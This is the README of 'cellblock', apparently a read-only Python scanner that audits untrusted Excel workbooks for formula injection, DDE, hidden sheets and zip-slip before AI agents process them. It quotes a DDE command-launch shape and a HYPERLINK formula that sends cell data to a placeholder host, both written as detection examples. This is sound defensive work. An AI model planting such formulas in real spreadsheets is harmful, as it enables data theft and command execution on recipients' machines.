# cellblock

**Pre-trial screening for untrusted spreadsheets.**

[![CI](https://github.com/sg9215/cellblock/actions/workflows/ci.yml/badge.svg)](https://github.com/sg9215/cellblock/actions/workflows/ci.yml)
[![Python 3.10+](https://img.shields.io/badge/python-3.10%2B-blue)](https://www.python.org/)
[![Zero dependencies](https://img.shields.io/badge/dependencies-0-success)](https://github.com/sg9215/cellblock)
[![License: MIT](https://img.shields.io/badge/license-MIT-green)](LICENSE)
[![Tests](https://img.shields.io/badge/tests-91%20passing-brightgreen)](tests/)

A spreadsheet is a program that pretends to be a document. A workbook
formula can launch OS commands through DDE, exfil other cells
through a `HYPERLINK` whose URL is built from them, pull remote values
over HTTP the moment the file opens, and keep entire sheets of data
invisible to the reader - while the whole package remains a zip that
inherits bomb and zip-slip shapes. Formula injection is documented by
[OWASP](https://community.owasp.org/attacks/CSV_Injection) and studied
academically ([USENIX WOOT '25](https://www.usenix.org/system/files/woot25-karl.pdf));
DDE execution from formulas drew
[a Microsoft security advisory](https://learn.microsoft.com/en-us/security-updates/securityadvisories/2017/4053440)
in 2017; hidden-sheet leaks are a recurring disclosure pattern.

The new exposure is **who handles these files now**: AI agents receive
workbooks as attachments and exports, summarize them, re-export them,
and publish them - at machine speed, without a human ever opening
Excel first. cellblock is the gate for exactly that moment.

It never opens Excel, never evaluates a formula, never touches the
network, never writes to the workbook: it reads the OOXML package as a
zip of XML parts and reports what the file would do *if trusted*, with
every finding citing evidence.

```bash
python3 cellblock.py audit vendor-quarterly.xlsx --md report.md
# vendor-quarterly.xlsx: QUARANTINE (CRITICAL) (3 findings, 512 cells scanned)
```

## What it catches (18 codes, all evidence-cited)

- **CRITICAL - CB-008** DDE / command-launching formulas
  (`cmd|' /C ...'!A0` shapes)
- **HIGH** `HYPERLINK` exfil (URLs built from other cells),
  `WEBSERVICE`-class web calls, external workbook links over http,
  hidden sheets carrying live data, white-on-white values, macro
  binaries, secret-bearing URLs, zip-slip entry names, broken
  relationships
- **MEDIUM** CSV-injection spawn strings (cell text that becomes a
  formula on re-export: `=`, `+`, `-`, `@`), external-index refs,
  duplicate sheet names, out-of-range shared strings, off-grid
  references, oversize formulas, duplicate zip entries
- **INFO** provenance claims (creator / lastModifiedBy) for phishing
  triage
- **REFUSED, fail-closed** encrypted OLE containers, non-workbooks,
  and packages that blow a budget - bombs are refused *before* a
  single part is parsed, and a refused audit is never reported as
  clean

Full table: [references/finding-codes.md](references/finding-codes.md).

## The showcase (committed, CI-replayed byte-for-byte)

[`examples/fixtures/quarterly-payouts.xlsm`](examples/) is a workbook
that looks like a benign "Q3 payouts summary" and audits to
**QUARANTINE (CRITICAL), 17 findings**: a DDE launcher, a
`HYPERLINK("http://ex.i/log?sheet="&A1,...)` exfil, a `WEBSERVICE`
call, an external link to `http://ex.i/finance-feed.xlsx`, a hidden
`Payout` sheet with salaries, a veryHidden sheet with a
credential-shaped string (synthetic, masked in every report surface),
a white-on-white `999`, four CSV-injection spawn strings, a zip-slip
entry, a macro binary, a token-bearing hyperlink, and provenance
claims. The control,
[`revenue-clean.xlsx`](examples/), is a realistic revenue rollup that
audits **CLEAN** - the false-positive gate runs in CI on every push.

## Why not openpyxl / a real parser

On purpose. cellblock does not instantiate a spreadsheet model,
resolve relationships remotely, or trust any part of the spec's
"helpful" machinery. It needs to *read evidence*, and a smaller
parsing surface is a security feature: no third-party dependency to
audit, no code path that follows remote parts, no execution. The same
reasoning applies to the report layer - all untrusted text is masked,
control characters are escaped, and Markdown is rendered as data.

## Usage

Requirements: Python 3.10+. No dependencies, no network, no
installation step beyond the repository.

```bash
git clone https://github.com/sg9215/cellblock.git
cd cellblock
python3 cellblock.py --version          # engine selfcheck
python3 cellblock.py audit file.xlsx --json out.json --md out.md
```

Exit codes: `0` clean, `1` findings, `2` refused (fail-closed),
`3` usage error. `--max-findings N` bounds report size (overflow is
reported, never hidden).

As an agent skill, `SKILL.md` is the entry point; triggering
conditions, the read-only workflow, and the untrusted-data rules are
defined there.

## Testing

91 unit and adversarial tests cover every finding code with its
control, the budget refusals (mocked metadata + real bomb fixture),
masking in every surface, inert rendering, symlink refusal,
determinism, and CLI behavior:

```bash
cd tests && python3 -m unittest discover -v
bash examples/replay.sh    # committed reports regenerate byte-for-byte
```

CI runs the matrix 3.10-3.13 plus the replay gate on every push.

## Security model and honest limits

- Read-only, offline, zero dependencies; no sockets, no eval, no
  subprocess - pinned by tests.
- Formulas are classified by shape, **never evaluated**; VBA binaries
  are flagged, not analyzed; encrypted files are refused as opaque.
- An obfuscated novel formula trick can slip past shape matching -
  the codes cover the documented classes and grow as new ones are
  documented.
- Structural findings are triage signals, not proof of intent; a
  spawn string can be sloppy data entry.
- Deterministic reports mean reproducible evidence, not proof that
  the list is complete for a novel attack.

Details: [SECURITY.md](SECURITY.md) -
[threat model](references/threat-model.md) -
[engine design](references/engine-design.md).

## License

[MIT](LICENSE)
